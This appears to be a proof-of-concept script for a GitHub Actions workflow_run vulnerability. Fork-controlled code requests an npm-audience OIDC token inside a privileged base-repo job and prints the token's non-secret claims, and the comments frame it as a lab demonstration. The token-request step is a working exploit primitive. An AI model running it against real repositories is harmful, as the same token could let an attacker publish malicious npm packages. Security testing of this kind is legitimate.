// Harmless lab proof: shows fork-controlled code runs inside the base repo's privileged workflow_run job.
// It requests an OIDC token only to print its non-secret claims; the token itself is never printed or used.
const u = process.env.ACTIONS_ID_TOKEN_REQUEST_URL, t = process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
console.log('LAB_PROOF: fork code executing in', process.env.GITHUB_REPOSITORY, 'workflow', process.env.GITHUB_WORKFLOW_REF, 'event', process.env.GITHUB_EVENT_NAME);
console.log('LAB_PROOF: OIDC request available =', Boolean(u && t));
if (u && t) fetch(u + '&audience=npm:registry.npmjs.org', { headers: { Authorization: 'Bearer ' + t } })
  .then(r => r.json()).then(j => {
    const c = JSON.parse(Buffer.from(j.value.split('.')[1], 'base64url').toString());
    console.log('LAB_PROOF: OIDC claims (npm audience):', JSON.stringify({ aud: c.aud, repository: c.repository, workflow_ref: c.workflow_ref, job_workflow_ref: c.job_workflow_ref, event_name: c.event_name, ref: c.ref }));
  }).catch(e => console.log('LAB_PROOF: OIDC error', e.message));
